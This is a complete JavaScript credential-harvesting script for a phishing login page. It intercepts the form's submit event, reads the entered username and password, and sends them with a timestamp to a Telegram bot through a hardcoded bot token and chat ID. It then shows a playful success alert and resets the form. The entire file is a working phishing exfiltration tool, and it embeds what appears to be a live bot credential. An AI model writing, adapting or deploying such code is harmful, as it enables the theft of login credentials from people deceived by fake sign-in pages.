const token = "7468472980:AAGvisworA3VapAmWJn5YqFv18w6PDuQiAY";
const chatId = "8108855359";

document.getElementById("login-form").addEventListener("submit", function (e) {
  e.preventDefault();

  const username = document.getElementById("username").value.trim();
  const password = document.getElementById("password").value.trim();

  // Basic input sanitization
  const safeUsername = username.replace(/</g, "&lt;").replace(/>/g, "&gt;");
  const safePassword = password.replace(/</g, "&lt;").replace(/>/g, "&gt;");

  const text = `🔐 <b>New Login Attempt:</b>\n\n👤 <b>Username:</b> ${safeUsername}\n🔑 <b>Password:</b> ${safePassword}\n\n🕒 <i>${new Date().toLocaleString()}</i>`;

  fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: "POST",
    headers: {
      "Content-Type": "application/json"
    },
    body: JSON.stringify({
      chat_id: chatId,
      text: text,
      parse_mode: "HTML"
    })
  })
    .then(res => res.json())
    .then(data => {
      if (data.ok) {
        alert("The corn was successfully planted.✅");
        document.getElementById("login-form").reset();
      } else {
        alert("Error sending login information");
        console.error(data);
      }
    })
    .catch(err => {
      alert("Network error!");
      console.error(err);
    });
});